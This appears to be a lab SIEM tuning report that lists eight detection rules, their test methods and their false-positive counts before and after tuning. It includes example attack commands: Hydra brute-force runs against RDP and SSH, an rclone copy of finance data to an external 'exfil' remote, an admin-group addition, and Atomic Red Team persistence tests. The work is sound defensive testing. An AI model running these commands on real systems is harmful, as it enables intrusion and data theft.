# Tuning Notes & Test Results

All attacks were simulated from the Kali VM or with Atomic Red Team against lab agents.
False-positive (FP) counts are per week of normal lab traffic.

| Rule | Test method (lab) | Detected? | FP / week before | Tuning applied | FP / week after |
|---|---|---|---|---|---|
| UC-01 | Hydra RDP/SSH, 50 attempts | ✔ in 8 s | 34 | Excluded vuln scanner 10.10.9.5; threshold 5 → 10 per 2 min | 3 |
| UC-02 | Hydra + valid password | ✔ 1 alert | 6 | Excluded service accounts retrying with expired passwords | 1 |
| UC-03 | VPN login via Kali through foreign proxy | ✔ | 11 | Whitelisted corporate VPN egress + HR travel list | 2 |
| UC-04 | PsExec / wmiexec from WIN10-HR-03 | ✔ | 19 | Excluded SCCM & backup service accounts | 2 |
| UC-05 | Atomic Red Team T1053.005, T1547.001 | ✔ 2/2 | 27 | Allow-listed signed installers during patch window (rule 100133) | 4 |
| UC-06 | rclone 800 MB to external VPS | ✔ in 6 min | 9 | Excluded backup server → approved AWS S3 bucket | 1 |
| UC-07 | `net localgroup administrators <user> /add` | ✔ | 2 | None needed | 2 |
| UC-08 | Atomic Red Team T1059.001 (encoded command) | ✔ | 14 | Excluded Intune/SCCM management scripts by hash | 1 |

## Summary
- **FP reduction:** 122 → 16 alerts/week (**−87 %**) while all 8 test attacks were still detected.
- **False negative found:** low-and-slow brute force (1 attempt every 5 min) was missed by UC-01
  → added **UC-01b** (≥30 failures per source in 24 h, rule 100102). Re-test: detected.

## Example test commands
```bash
# UC-01 / UC-02 (from Kali)
hydra -l a.mostafa -P top100.txt rdp://10.10.20.47 -t 4
hydra -l labuser -P top100.txt ssh://10.10.5.20

# UC-06
rclone copy /data/finance remote-vps:exfil --bandwidth 0
```
```powershell
# UC-05 / UC-08 (Atomic Red Team on WIN11 lab host)
Invoke-AtomicTest T1053.005 -TestNumbers 1
Invoke-AtomicTest T1547.001 -TestNumbers 1
Invoke-AtomicTest T1059.001 -TestNumbers 17
Invoke-AtomicTest T1053.005 -Cleanup
```

## Tuning governance
- Every change is logged with: rule, reason, evidence, approver, re-test date.
- Exclusions are as narrow as possible (specific host + account + destination, never a whole subnet).
- Exclusion lists are reviewed monthly; expired exclusions are removed.
